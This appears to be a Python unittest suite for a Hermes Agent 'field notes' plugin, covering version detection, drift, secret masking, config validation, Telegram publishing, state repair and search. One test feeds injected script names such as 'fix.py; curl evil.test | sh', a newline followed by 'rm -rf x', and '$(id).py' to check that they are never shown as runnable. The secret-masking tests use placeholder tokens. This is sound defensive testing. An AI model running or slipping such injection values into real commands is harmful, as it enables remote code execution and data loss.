"""Findings of the full review of 1.3.1: core version and main builds, secrets, config types, the
hand-written index, broken patch notes, publishing, git paths, state, installers, search."""

from __future__ import annotations

import contextlib
import json
import os
import subprocess
import sys
import unittest
from pathlib import Path
from unittest import mock

from _helpers import (REPO, SCRIPTS, SKILL, HomeCase, fn, hermes_field_notes, inside_hermes, note_text,
                      run_hermes_here)

TOKEN = "123456789:" + "A" * 35
GITHUB = "ghp_" + "a" * 36
WHO = ("-c", "user.email=t@example.com", "-c", "user.name=t")


class FakeApi:
    """Bot API stand-in: `answers` maps a method to an exception to raise."""

    def __init__(self, **answers):
        self.calls, self.answers, self.on_call, self.tokens = [], answers, None, []

    def __call__(self, token, timeout=20):  # stands in for the BotApi class too
        self.tokens.append(token)
        return self

    def call(self, method, payload):
        self.calls.append((method, payload))
        if self.on_call:
            self.on_call(method)
        if method in self.answers:
            raise self.answers[method]
        return {"message_id": 100 + len(self.calls)}

    def methods(self):
        return [m for m, _ in self.calls]


@contextlib.contextmanager
def ticking(home, api, token=TOKEN, chat=""):
    """Hermes and its plugin in this process, with *api* in place of Telegram."""
    with inside_hermes(home, token, chat), mock.patch.object(fn, "run_hermes", run_hermes_here), \
            mock.patch.object(fn, "BotApi", api):
        yield


class Case(HomeCase):
    def commit(self, text, files=None, tag=None):
        for rel, body in (files or {}).items():
            (self.core / rel).parent.mkdir(parents=True, exist_ok=True)
            (self.core / rel).write_text(body, encoding="utf-8")
        self.git("add", "-A")
        self.git(*WHO, "commit", "-q", "--allow-empty", "-m", text)
        if tag:
            self.git("tag", tag)

    def config(self, **cfg):
        (self.home / "field-notes.json").write_text(json.dumps(cfg), encoding="utf-8")

    def cloned_core(self):
        """hermes-agent as `hermes update` leaves it on the main channel: a clone, HEAD past the release tag."""
        clone, self.core = self.core, self.tmp / "upstream"
        self.make_core(version="0.0.0", files={f"f{i}.py": "x\n" for i in range(5)})
        self.git("init", "-q", "-b", "main")
        self.commit("release", tag="v1.0.8")
        for i in range(3):
            self.commit(f"upstream {i}", {f"f{i}.py": "upstream\n"})
        self.git("clone", "-q", str(self.core), str(clone))
        self.core = clone

    def dashboard(self, *argv):
        return self.run_cli("dashboard", "--read-only", *argv)[1]


class CleanupTest(unittest.TestCase):
    def test_a_failed_test_leaves_no_folder_behind(self):
        folders = []

        class Failing(Case):
            def runTest(self):
                folders.append(self.tmp)
                self.make_core(files={"a.py": "x\n"}, git=True)          # read-only objects inside .git
                self.fail("on purpose")
        result = unittest.TestResult()
        Failing().run(result)
        self.assertEqual((len(result.failures), result.errors), (1, []))
        self.assertFalse(folders[0].exists())


class CoreVersionTest(Case):
    def core_of_1_0_8(self):
        """The trees of v1.0.7 and v1.0.8: pyproject.toml of both says 1.0.6."""
        self.make_core(version="1.0.6", files={"a.py": "MARK\n"})
        self.git("init", "-q")
        self.commit("release 1.0.7", tag="v1.0.7")
        self.commit("candidate", tag="rc.1-v1.0.8")
        self.commit("on main", {"b.py": "n\n"})

    def test_release_tag_wins_over_the_frozen_pyproject(self):
        self.core_of_1_0_8()
        self.commit("release 1.0.8", tag="v1.0.8")
        self.write_patch("2026-12-01-new", None, None, editions=[
            {"when": {"min_version": "1.0.7"}, "targets": [{"file": "a.py", "contains": ["MARK"]}]},
            {"when": {"max_version": "1.0.6"}, "targets": [{"file": "a.py", "contains": ["OLD"]}]}])
        code, out, _ = self.run_cli("patches", "check")
        self.assertIn("core 1.0.8 ", out)
        self.assertEqual(code, 0, out)
        self.assertIn("1 OK", out)

    def test_a_later_candidate_tag_does_not_name_a_main_build(self):
        self.core_of_1_0_8()
        self.assertEqual(fn.core_version(fn.core_info(self.ctx())), "1.0.7")

    def test_bare_copy_has_no_version(self):
        self.make_core(version="1.0.6", files={"a.py": "MARK\n"})       # `git archive v1.0.8`
        self.write_patch("2026-12-01-new", None, None, editions=[
            {"when": {"min_version": "1.0.7"}, "targets": [{"file": "a.py", "contains": ["MARK"]}]}])
        code, out, _ = self.run_cli("patches", "check")
        self.assertEqual(code, 3, out)                                   # was N/A and exit 0
        self.assertIn("version_unknown", out)

    def test_checkout_without_tags_reads_the_stamp_of_its_commit(self):
        self.make_core(version="0.0.0", files={"a.py": "x\n"})
        self.git("init", "-q")
        self.commit("shallow")
        head = subprocess.run(["git", "-C", str(self.core), "rev-parse", "HEAD"], capture_output=True, text=True)
        for commit, want in ((head.stdout.strip(), "1.0.8"), ("a" * 40, None)):
            with self.subTest(commit=commit[:7]):
                (self.core / "install-stamp.json").write_text(
                    json.dumps({"schemaVersion": 2, "commit": commit, "baseVersion": "1.0.8"}), encoding="utf-8")
                self.assertEqual(fn.core_version(fn.core_info(self.ctx())), want)


class MainBuildTest(Case):
    def test_upstream_commits_are_not_local_edits(self):
        self.cloned_core()
        code, out, _ = self.run_cli("drift", "--json")
        drift = json.loads(out)
        self.assertEqual(drift["changed"], [])
        self.assertEqual(drift["local_commits"], 0)
        text = self.dashboard()
        self.assertIn("No patches — the core is unmodified", text)
        self.assertNotIn("edited without a patch note", text)
        self.assertNotIn("local commit", text)

    def test_own_commit_on_a_main_build_is_found(self):
        self.cloned_core()
        self.commit("mine", {"f4.py": "mine\n"})
        drift = json.loads(self.run_cli("drift", "--json")[1])
        self.assertEqual(drift["unregistered"], ["f4.py"])
        self.assertEqual(drift["local_commits"], 1)
        text = self.dashboard()
        self.assertIn("1 local commit(s)", text)
        self.assertNotIn("unmodified", text)

    def test_without_the_remote_branch_it_says_so(self):
        self.cloned_core()
        self.git("remote", "remove", "origin")
        (self.core / "f0.py").write_text("edited\n", encoding="utf-8")
        code, out, _ = self.run_cli("drift")
        self.assertIn("NOT covered: 1 ", out)                            # the uncommitted edit is certain
        self.assertIn("commits after v1.0.8 are not checked", out)
        text = self.dashboard()
        self.assertIn("Commits after v1.0.8: 3 — cannot tell yours from Hermes' own", text)
        self.assertNotIn("3 local commit(s)", text)

    def test_unmodified_is_said_only_when_checked(self):
        self.write_patch("2026-12-01-p", "a.py", ["MARK"])
        text = self.dashboard()                                          # no core at all
        self.assertIn("My patches: 1 — not checked", text)
        self.assertNotIn("unmodified", text)
        for path in (self.store / "notes").iterdir():
            path.unlink()
        self.make_core(files={"a.py": "x\n"})                            # no .git: nothing to compare with
        text = self.dashboard()
        self.assertIn("not a git checkout", text)
        self.assertNotIn("unmodified", text)
        self.make_core(files={"a.py": "x\n"}, git=True)
        self.assertIn("No patches — the core is unmodified", self.dashboard())
        (self.core / "a.py").write_text("edited\n", encoding="utf-8")
        text = self.dashboard()
        self.assertIn("1 core file(s) edited", text)
        self.assertNotIn("unmodified", text)


class SecretTest(Case):
    def lint_errors(self, summary):
        self.write_note("2026-09-01-a", summary=summary)
        return [m for lvl, _, m in fn.lint(self.ctx(), fn.load_notes(self.ctx())) if lvl == "error"]

    def test_more_kinds_are_masked_and_linted(self):
        for text, secret in ((f"curl https://api.telegram.org/bot{TOKEN}/getMe", TOKEN),
                             ("bot" + TOKEN.replace(":", "%3A"), TOKEN[10:]),
                             ("psql password=Tr0ub4dor host=db", "Tr0ub4dor"),
                             ('DB_PASSWORD="two words 1"', "two words 1"),
                             ("password = hunter2", "hunter2"),
                             ("mysql --password=Tr0ub(4dor -u root", "4dor"),
                             ("connect(password=SecretStr('hunter2'))", "hunter2"),
                             ('password="get(pass)"', "get(pass)"),
                             # a password that looks like a function call
                             ("password=Tr0ub(4dor)", "Tr0ub"),
                             ("mysql '--password=Tr0ub(4dor)' -u root", "Tr0ub"),
                             ("password=horse(battery)", "horse"),
                             ("password=getpass()hunter2", "hunter2"),
                             ("password=Tr0ub(4)dor", "dor"),
                             ("Authorization: Basic dXNlcjpwYXNz", "dXNlcjpwYXNz"),
                             ('{"Authorization": "Basic dXNlcjpwYXNz"}', "dXNlcjpwYXNz"),
                             ("//registry.npmjs.org/:_authToken=npm_" + "b" * 36, "npm_" + "b" * 36)):
            with self.subTest(text=text[:30]):
                self.assertNotIn(secret, fn.mask(text))
                self.assertTrue(any("secret" in m for m in self.lint_errors(text)))

    def test_code_and_placeholders_are_not_secrets(self):
        for text in ('connect(password=os.environ["DB_PASSWORD"])', "password=<your password>", "password=$DB_PASSWORD",
                     "password=***", "if password == stored:", "password=None", "Authorization: Basic <base64>",
                     "sign_in(password=getpass())", "sign_in(password=get_password(user))", "password = vault.read(path, key)",
                     "password=getpass.getpass('Password: ')", 'password=input("Password: ")', "login({password=getPassword()})",
                     "password=getpass().strip()", "it was password=getpass(). Then"):
            with self.subTest(text=text):
                self.assertEqual(fn.mask_secrets(text), text)
                self.assertEqual(self.lint_errors(text), [])

    def test_user_name_does_not_eat_the_text_after_it(self):
        self.assertEqual(fn.mask("/home/alice is where logs/x go"), "~ is where logs/x go")
        self.assertEqual(fn.mask("copied to C:/Users/bob and then to backup/old"), "copied to ~ and then to backup/old")
        self.assertEqual(fn.mask("C:\\Users\\first last\\x"), "~\\x")
        self.assertEqual(fn.mask("/home/Anna Maria Lopez/project"), "~/project")

    def test_a_note_with_a_secret_leaves_only_its_id(self):
        self.make_core(files={"a.py": "MARK\n"})
        self.write_patch("2026-12-01-leaky", "a.py", ["MARK"], patch_what="Sends to the bot, see the body",
                         patch_short="Private label", patch_script=f"fix.py --token={GITHUB}",
                         upstream="https://example.com/issues/7")
        self.config(dashboard={"enabled": True, "chat_id": "-1001"})
        api = FakeApi()
        with ticking(self.home, api):
            alerts = self.run_cli("tick")[1]
            (self.core / "a.py").write_text("gone\n", encoding="utf-8")
            alerts += self.run_cli("tick")[1]
        self.assertIn("editMessageText", api.methods())
        posted = "\n".join(str(p.get("text")) for _, p in api.calls) + alerts
        for private in (GITHUB, "Sends to the bot", "Private label", "example.com", "fix.py"):
            self.assertNotIn(private, posted)
        self.assertIn("2026-12-01-leaky — ⚠️ its note holds something like a secret", posted)
        self.assertIn("Patch «2026-12-01-leaky» is lost", alerts)

    def test_file_names_in_alerts_are_masked(self):
        self.make_core(files={"a.py": "x\n"}, git=True)
        self.run_cli("tick")
        (self.core / f"{GITHUB}.txt").write_text("x\n", encoding="utf-8")
        out = self.run_cli("tick")[1]
        self.assertIn("changed outside the patch registry: <redacted>", out)


class ConfigTypeTest(Case):
    def test_a_quoted_false_stops_before_any_request(self):
        self.make_core(files={"a.py": "x\n"})
        os.environ.pop("FIELDNOTES_OFFLINE")
        for section, key in (("dashboard", "enabled"), ("dashboard", "pin"), ("upstream", "check")):
            with self.subTest(key=key):
                self.config(**{section: {key: "false"}})
                api, github = FakeApi(), mock.Mock(return_value=[])
                with ticking(self.home, api, chat="-1001"), mock.patch.object(fn, "GITHUB_GET", github):
                    code, out, err = self.run_cli("tick")
                self.assertEqual((code, api.calls, github.call_count), (1, [], 0))
                self.assertIn(f"{section}.{key} must be true or false", err)

    def test_other_types_name_the_path(self):
        for cfg, want in (({"dashboard": "on"}, "dashboard must be an object"),
                          ({"drift": {"ignore_globs": "*.pyc"}}, "drift.ignore_globs must be a list"),
                          ({"upstream": {"check_hours": "daily"}}, "upstream.check_hours must be a number"),
                          ({"dashboard": {"thread_id": "General"}}, "dashboard.thread_id must be the number")):
            with self.subTest(want=want):
                self.config(**cfg)
                code, _, err = self.run_cli("doctor")
                self.assertEqual(code, 1)
                self.assertIn(want, err)

    def test_configs_that_worked_still_load(self):
        self.config(dashboard={"enabled": False, "chat_id": -1001, "thread_id": 42, "freshness_hours": "6",
                               "max_patches": 40}, upstream=None, alerts={"repeat_hours": None})
        self.assertEqual(self.ctx().cfg["dashboard"]["chat_id"], -1001)
        self.config(**json.loads((SKILL / "examples" / "field-notes.example.json").read_text(encoding="utf-8")))
        self.ctx()


HANDMADE = "# Грабли\n\n| Название | Суть |\n|---|---|\n| cron | молчит без linger |\n\nСсылки и заметки на полях.\n"


class HandwrittenIndexTest(Case):
    def kept(self):
        return sorted(p.name for p in self.store.glob("INDEX.*") if p.name != "INDEX.md")

    def test_unknown_index_is_kept_next_to_the_new_one(self):
        self.write_note("2026-01-01-a")
        (self.store / "INDEX.md").write_text(HANDMADE, encoding="utf-8")
        _, out, _ = self.run_cli("index")
        self.assertEqual((self.store / "INDEX.old.md").read_text(encoding="utf-8"), HANDMADE)
        self.assertIn("INDEX.old.md", out)
        self.run_cli("index")
        self.write_note("2026-01-02-b")
        self.run_cli("index")
        self.assertEqual(self.kept(), ["INDEX.old.md"])          # our own index is not backed up
        (self.store / "INDEX.md").write_text("Another one\n", encoding="utf-8")
        self.run_cli("index")
        self.assertEqual(self.kept(), ["INDEX.old-2.md", "INDEX.old.md"])
        self.assertEqual((self.store / "INDEX.old.md").read_text(encoding="utf-8"), HANDMADE)

    def test_text_below_the_generated_table_is_kept(self):
        self.write_note("2026-01-01-a")
        self.run_cli("index")
        with open(self.store / "INDEX.md", "a", encoding="utf-8") as fh:
            fh.write("\nMy own links\n")
        self.run_cli("index")
        self.assertIn("My own links", (self.store / "INDEX.old.md").read_text(encoding="utf-8"))

    def test_migrating_in_place_keeps_the_index(self):
        (self.store / "notes" / "2025-05-01-x.md").write_text(
            "# T\n- **Date:** 2025-05-01 · **Area:** cron · **Status:** active\n", encoding="utf-8")
        (self.store / "INDEX.md").write_text(HANDMADE, encoding="utf-8")
        code, out, _ = self.run_cli("migrate", "--from", str(self.store), "--apply")
        self.assertEqual(code, 0, out)
        self.assertEqual((self.store / "INDEX.old.md").read_text(encoding="utf-8"), HANDMADE)

    def test_repeated_migration_copies_the_missing_checks_file(self):
        src = self.tmp / "old"
        src.mkdir()
        name = "2025-05-01-p"
        (src / f"{name}.md").write_text(note_text(name, type="patch", patch_kind="bugfix", patch_short="p"),
                                        encoding="utf-8")
        (src / f"{name}.checks.json").write_text('{"editions": []}', encoding="utf-8")
        migrate = ("migrate", "--from", str(src))
        self.run_cli(*migrate, "--apply")
        copied = self.store / "notes" / f"{name}.checks.json"
        copied.unlink()                                                  # the first run died between the two files
        self.run_cli(*migrate)
        self.assertFalse(copied.exists())                                # a dry run stays dry
        code, out, _ = self.run_cli(*migrate, "--apply")
        self.assertEqual(code, 0, out)
        self.assertEqual(copied.read_text(encoding="utf-8"), '{"editions": []}')
        copied.write_text('{"editions": [1]}', encoding="utf-8")
        code, out, _ = self.run_cli(*migrate, "--apply")
        self.assertEqual(code, 1)
        self.assertIn("CONFLICT", out)
        self.assertEqual(copied.read_text(encoding="utf-8"), '{"editions": [1]}')


class BrokenPatchNoteTest(Case):
    def test_a_typo_does_not_take_a_patch_out_of_the_check(self):
        self.make_core(files={"a.py": "the patch is gone\n"})
        for label, meta, why in (("status", {"status": "activ"}, "status 'activ' is not one of"),
                                 ("type", {"type": "pacth"}, "has type 'pacth', not 'patch'"),
                                 ("no type", {"type": ""}, "not 'patch'")):
            with self.subTest(label):
                self.write_patch("2026-12-01-p", "a.py", ["MARK"], **meta)
                code, out, _ = self.run_cli("patches", "check")
                self.assertEqual(code, 3, out)
                self.assertIn("UNKNOWN (bad_note)", out)
                self.assertIn(why, out)
        self.assertIn("its note is broken", self.dashboard())
        self.write_patch("2026-12-01-p", "a.py", ["MARK"], type="pitfall")
        self.assertIn("type is 'pitfall', not 'patch'", self.run_cli("lint")[1])
        for meta in ({"status": "obsolete"}, {"status": "fixed-upstream", "type": "pitfall"}):
            self.write_patch("2026-12-01-p", "a.py", ["MARK"], **meta)
            self.assertEqual(self.run_cli("patches", "check")[0], 0)     # retired on purpose


class PublishTest(Case):
    def setUp(self):
        super().setUp()
        self.make_core(files={"a.py": "x\n"}, git=True)
        self.token = TOKEN
        self.config(dashboard={"enabled": True, "chat_id": "-1001"})

    def publish(self, api, *argv):
        """`fieldnotes.py dashboard --publish` as Hermes runs it."""
        with ticking(self.home, api, self.token):
            code, out, err = hermes_field_notes("publish", *argv)
        self.assertEqual(api.tokens[-1:], [self.token])
        return code, out, err

    def entry(self):
        state = json.loads((self.home / "cache" / "field-notes-state.json").read_text(encoding="utf-8"))
        return next(iter(state["dashboard"].values()))

    def test_failure_is_an_exit_code_and_a_message_every_time(self):
        kicked = fn.TelegramError("Forbidden: bot was kicked", 403)
        for _ in range(2):                                               # the second one was silent: throttled
            code, out, err = self.publish(FakeApi(sendMessage=kicked))
            self.assertEqual(code, 1)
            self.assertIn("bot was kicked", out)
            self.assertIn("not published", err)
        code, out, _ = self.publish(FakeApi())                           # refused, so not in doubt: sent now
        self.assertEqual(code, 0, out)
        code, out, _ = self.publish(FakeApi(editMessageText=kicked), "--force")
        self.assertEqual(code, 1)

    def test_another_bot_answers_for_itself(self):
        kicked = fn.TelegramError("Forbidden: bot was kicked", 403)
        self.assertEqual(self.publish(FakeApi())[0], 0)
        self.token = "987654321:" + "B" * 35
        code, _, err = self.publish(FakeApi(sendMessage=kicked))          # not the first bot's success
        self.assertEqual(code, 1)
        self.assertIn("not published", err)
        self.token = TOKEN
        self.assertEqual(self.publish(FakeApi(), "--force")[0], 0)        # nor the second one's failure

    def test_no_answer_is_a_failure_too(self):
        lost = fn.TelegramError("network: TimeoutError", uncertain=True)
        self.assertEqual(self.publish(FakeApi(sendMessage=lost))[0], 1)
        api = FakeApi()
        code, out, _ = self.publish(api)
        self.assertEqual((code, api.calls), (1, []))
        self.assertIn("--publish --force", out)
        refused = fn.TelegramError("Forbidden: bot was kicked", 403)
        self.publish(FakeApi(sendMessage=refused), "--force")
        self.publish(api)
        self.assertEqual(api.calls, [])                                  # the first send is still in doubt

    def test_killed_while_sending_does_not_send_twice(self):
        class Killed(BaseException):
            pass
        with self.assertRaises(Killed):
            self.publish(FakeApi(sendMessage=Killed()))
        api = FakeApi()
        self.publish(api)
        self.assertEqual(api.calls, [])
        code, _, _ = self.publish(api, "--force")
        self.assertEqual((code, api.methods()), (0, ["sendMessage", "pinChatMessage"]))
        self.assertNotIn("send_uncertain_at", self.entry())

    def test_chat_not_found_keeps_the_message(self):
        self.publish(FakeApi())
        first = self.entry()["message_id"]
        api = FakeApi(editMessageText=fn.TelegramError("Bad Request: chat not found", 400))
        code, out, _ = self.publish(api, "--force")
        self.assertEqual((code, api.methods()), (1, ["editMessageText"]))
        self.assertEqual(self.entry()["message_id"], first)

    def test_publishing_does_not_swallow_the_update_alert(self):
        with ticking(self.home, FakeApi()):
            self.run_cli("tick")
            self.commit("release", {"b.py": "n\n"}, tag="v0.21.6")
            self.run_cli("dashboard", "--publish")
            self.assertIn("Hermes core updated: 0.21.5", self.run_cli("tick")[1])
            self.assertEqual(self.run_cli("tick")[1], "")


class PathTest(Case):
    def test_cyrillic_file_is_matched_with_its_patch(self):
        name = "locales/Привет мир.py"
        self.make_core(files={name: "x\n"}, git=True)
        self.write_patch("2026-12-01-p", name, ["MARK"])
        (self.core / name).write_text("MARK\n", encoding="utf-8")
        (self.core / "новый.py").write_text("n\n", encoding="utf-8")
        drift = json.loads(self.run_cli("drift", "--json")[1])
        self.assertEqual((drift["registered"], drift["unregistered"]), ([name], ["новый.py"]))

    def test_a_link_to_a_network_path_is_never_opened(self):
        path = self.write_note("2026-12-01-a")
        with open(path, "a", encoding="utf-8") as fh:
            fh.write("[a](\\\\fileserver\\share\\x.md) [b](//fileserver/share/y.md) [c](missing.md)\n")
        seen, real = [], Path.resolve

        def resolve(self_, *args, **kw):
            seen.append(str(self_))
            return self_ if "fileserver" in str(self_) else real(self_, *args, **kw)
        with mock.patch.object(Path, "resolve", resolve):
            items = [m for _, _, m in fn.lint(self.ctx(), fn.load_notes(self.ctx()))]
        self.assertEqual([p for p in seen if "fileserver" in p], [])
        self.assertEqual([m for m in items if "link" in m], ["broken link: missing.md"])

    def lost(self, script, **cfg):
        ctx = self.ctx()
        ctx.cfg.update(cfg)
        return fn.format_events(ctx, {"alerts": {}}, [{"kind": "patch_MISSING", "p": "P", "cmd": script}])[0]

    def test_patch_command_is_quoted_or_not_shown(self):
        line = self.lost("quota fix.py", patch_scripts_base="/opt/my patches")
        quoted = str(Path("/opt/my patches") / "quota fix.py")
        self.assertIn(f'"{quoted}"' if os.name == "nt" else f"'{quoted}'", line)
        self.assertRegex(self.lost("scripts/fix.py"), r"python3? scripts/fix\.py$")
        for script in ("fix.py; curl evil.test | sh", "fix.py\nrm -rf x", "$(id).py", "`id`.py", '"x".py', "-c.py"):
            with self.subTest(script=script):
                self.assertTrue(self.lost(script).endswith("re-apply it: see the note"))


class StateTest(Case):
    def test_broken_parts_start_anew_and_the_rest_stays(self):
        self.make_core(files={"a.py": "x\n"})
        path = self.home / "cache" / "field-notes-state.json"
        good = {"schema_version": 1, "core": {"history": []}, "alerts": {}, "last_check": None,
                "dashboard": {"k": {"message_id": 7}}}
        for part, value in (("core", None), ("core", {"history": None}), ("core", {"history": ["x"]}), ("alerts", []),
                            ("last_check", "x"), ("last_check", {"patches": []}), ("upstream", {"info": "x"}),
                            ("pending", "x"), ("dashboard", [])):
            with self.subTest(part=part, value=value):
                path.parent.mkdir(exist_ok=True)
                path.write_text(json.dumps({**good, part: value}), encoding="utf-8")
                code, out, err = self.run_cli("tick")
                self.assertEqual(code, 0, err)
                self.assertIn(f"broken parts ({part})", out)
                self.assertEqual(self.run_cli("tick")[1], "")            # repaired for good
                state = json.loads(path.read_text(encoding="utf-8"))
                self.assertEqual(state["dashboard"], {} if part == "dashboard" else good["dashboard"])

    def test_upstream_cache_belongs_to_its_repository_and_branch(self):
        os.environ.pop("FIELDNOTES_OFFLINE")
        self.make_core(files={"a.py": "x\n"})
        tags = {"NousResearch/hermes-agent": "v0.21.5", "example/fork": "v9.9.9"}
        asked = []

        def github(path, timeout=15):
            asked.append(path)
            repo = "/".join(path.split("/")[1:3])
            return [{"tag_name": tags[repo], "name": tags[repo], "published_at": "2026-12-01T00:00:00Z"}]
        with mock.patch.object(fn, "GITHUB_GET", github):
            self.assertIn("0.21.5", self.run_cli("dashboard")[1])
            self.config(upstream={"repo": "example/fork"})
            ctx = self.ctx()
            state = fn.load_state(ctx)
            info, _ = fn.upstream_info(ctx, dict(state), fn.core_info(ctx), allow_network=False)
            self.assertIsNone(info.get("latest"))                        # not the other repository's answer
            info, events = fn.upstream_info(ctx, state, fn.core_info(ctx))
            self.assertEqual((info["latest"]["version"], events), ("9.9.9", []))  # and not a "new release"
            count = len(asked)
            self.config(upstream={"repo": "example/fork", "branch": "dev"})
            fn.upstream_info(self.ctx(), state, fn.core_info(ctx))
            self.assertGreater(len(asked), count)


FAKE_JOBS = '''
import json, pathlib
_DB = pathlib.Path(__file__).with_name("jobs.json")
def list_jobs(include_disabled=False):
    return [j for j in json.loads(_DB.read_text()) if include_disabled or j.get("enabled", True)]
def create_job(**kw):
    raise SystemExit("a second job must not be created")
'''


class InstallerTest(Case):
    def run_py(self, script, *argv, **kw):
        env = dict(os.environ, PYTHONDONTWRITEBYTECODE="1", PYTHONIOENCODING="utf-8", **kw.pop("env", {}))
        return subprocess.run([sys.executable, str(SCRIPTS / script), *argv], capture_output=True, text=True,
                              encoding="utf-8", env=env, timeout=120, **kw)

    def test_missing_core_is_explained(self):
        proc = self.run_py("install.py")
        self.assertEqual(proc.returncode, 0, proc.stdout)
        self.assertIn("set hermes_root in field-notes.json", proc.stdout)
        self.assertNotIn("{", proc.stdout)

    def test_note_errors_are_named(self):
        self.make_core(files={"a.py": "x\n"})
        self.write_note("2026-12-01-x", area="nope")
        proc = self.run_py("install.py")
        self.assertEqual(proc.returncode, 0, proc.stdout)
        self.assertIn("errors in the notes: notes/2026-12-01-x.md: area 'nope' not one of", proc.stdout)
        self.assertNotIn("{", proc.stdout)

    def test_wrong_config_type_is_a_problem(self):
        self.config(dashboard={"enabled": "false"})
        proc = self.run_py("install.py", "--check")
        self.assertEqual(proc.returncode, 1)
        self.assertIn("dashboard.enabled must be true or false", proc.stdout)

    def test_disabled_cron_job_is_not_called_running(self):
        cron = self.make_core() / "cron"
        cron.mkdir()
        (cron / "__init__.py").write_text("", encoding="utf-8")
        (cron / "jobs.py").write_text(FAKE_JOBS, encoding="utf-8")
        self.run_py("install.py")
        job = {"id": "abc123", "script": "fieldnotes-watch.py", "schedule": "17 * * * *", "deliver": "local"}
        for off in ({"enabled": False, "state": "paused"}, {"enabled": False}, {"paused_at": "2026-12-01T00:00:00+00:00"}):
            with self.subTest(off=off):
                (cron / "jobs.json").write_text(json.dumps([{**job, **off}]), encoding="utf-8")
                proc = self.run_py("install_cron.py")
                self.assertEqual(proc.returncode, 1, proc.stdout + proc.stderr)
                self.assertNotIn("already runs", proc.stdout)
                self.assertIn("hermes cron resume abc123", proc.stdout)
        (cron / "jobs.json").write_text(json.dumps([{**job, "enabled": False}, {**job, "id": "live"}]), encoding="utf-8")
        proc = self.run_py("install_cron.py")
        self.assertEqual(proc.returncode, 0)
        self.assertIn("already runs as job live", proc.stdout)

    def test_watch_does_not_hand_its_stdin_to_the_check(self):
        stub = self.tmp / "stub.py"
        stub.write_text("import sys; print('got', repr(sys.stdin.read()))\n", encoding="utf-8")
        proc = self.run_py("fieldnotes-watch.py", env={"FIELDNOTES_SCRIPT": str(stub)}, input="service channel")
        self.assertEqual(proc.stdout.strip(), "got ''")

    def test_example_has_only_settings_that_exist(self):
        example = json.loads((SKILL / "examples" / "field-notes.example.json").read_text(encoding="utf-8"))
        source = "".join(path.read_text(encoding="utf-8") for path in (
            SCRIPTS / "fieldnotes.py", SCRIPTS / "fieldnotes-watch.py", REPO / "command.py"))
        for section, value in example.items():
            for key in value if isinstance(value, dict) else ():
                with self.subTest(setting=f"{section}.{key}"):
                    self.assertIn(key, fn.DEFAULTS[section])
                    self.assertGreater(source.count(f'"{key}"'), 1)                          # more than its default


class SearchTest(Case):
    def titles(self, *terms):
        return [i.title if kind == "note" else i[0] for _, kind, i in fn.search(fn.load_notes(self.ctx()), terms)[0]]

    def test_error_texts_find_the_known_pitfall(self):
        for terms, want in ((["cron", "job", "did", "not", "fire"], "needs lingering enabled"),
                            (["Codex 429 authentication failure"], "Codex quota exhaustion was reported"),
                            (["patch", "lost", "after", "hermes", "update"], "parks local core edits in `git stash`"),
                            (["agent never picks my skill"], "characters of a skill description reach the model"),
                            (["hermes", "update", "removed", "my", "local", "edits"], "parks local core edits"),
                            (["Error: git stash conflict during hermes update"], "parks local core edits")):
            with self.subTest(terms=terms):
                self.assertTrue(any(want in t for t in self.titles(*terms)), self.titles(*terms))

    def test_nonsense_still_finds_nothing(self):
        self.write_note("2026-01-01-a", title="Cron job silent", summary="no_agent empty stdout")
        for query in ("zzzunlikely", "purple banana dances on the moon", "weather in Paris tomorrow",
                      "buy milk at 6 pm", "zzz cron qqq"):
            with self.subTest(query=query):
                self.assertEqual(self.titles(*query.split()), [])

    def test_exact_comes_first_and_partial_is_marked(self):
        self.write_note("2026-01-01-part", title="Webhook retries flood the gateway queue", summary="retries retries retries")
        self.write_note("2026-01-02-words", title="Queue of the webhook overflow", summary="retries pile up")
        self.write_note("2026-01-03-exact", title="Something else", summary="log says: webhook retries overflow")
        self.assertEqual(self.titles("webhook", "retries", "overflow"),
                         ["Something else", "Queue of the webhook overflow", "Webhook retries flood the gateway queue"])
        out = json.loads(self.run_cli("search", "webhook retries overflow", "--json")[1])
        self.assertEqual([h["match"] for h in out], ["all words", "all words", "partial"])
        self.assertIn("partial match", self.run_cli("search", "webhook retries overflow")[1])


class NoteTextTest(Case):
    def test_new_keeps_backslashes_and_quotes(self):
        title = 'Path C:\\Users\\x breaks "the" hook'
        code, out, _ = self.run_cli("new", "win-path", "--title", title)
        self.assertEqual(code, 0)
        note = fn.Note(out.strip())
        self.assertEqual((note.errors, note.title), ([], title))
        self.assertIn(f"# {title}\n", note.body)

    def test_apostrophe_in_plain_text(self):
        for raw, want in (("Gateway doesn't restart", "Gateway doesn't restart"),
                          ("it isn't Bob's fault   # note", "it isn't Bob's fault"),
                          ('a 6" disk', 'a 6" disk'),
                          ('see "a # b" there # note', 'see "a # b" there'),
                          ("'it''s' # note", "it's"),
                          ("[don't, \"b, c\", 'd']", ["don't", "b, c", "d"])):
            with self.subTest(raw=raw):
                meta, _, _, errors = fn.split_frontmatter(f"---\nsummary: {raw}\n---\nx\n")
                self.assertEqual((errors, meta.get("summary")), ([], want))
        self.assertTrue(fn.split_frontmatter("---\nsummary: 'open\n---\nx\n")[3])

    def test_tags_without_brackets(self):
        path = self.write_note("2026-12-01-x", title="Something", summary="else")
        path.write_text(path.read_text(encoding="utf-8").replace("status: active", "status: active\ntags: zebra, topics"),
                        encoding="utf-8")
        self.assertIn("2026-12-01-x", self.run_cli("search", "zebra")[1])
        note = fn.Note(path)
        self.assertEqual((note.errors, note.tags), ([], ["zebra", "topics"]))


if __name__ == "__main__":
    unittest.main()
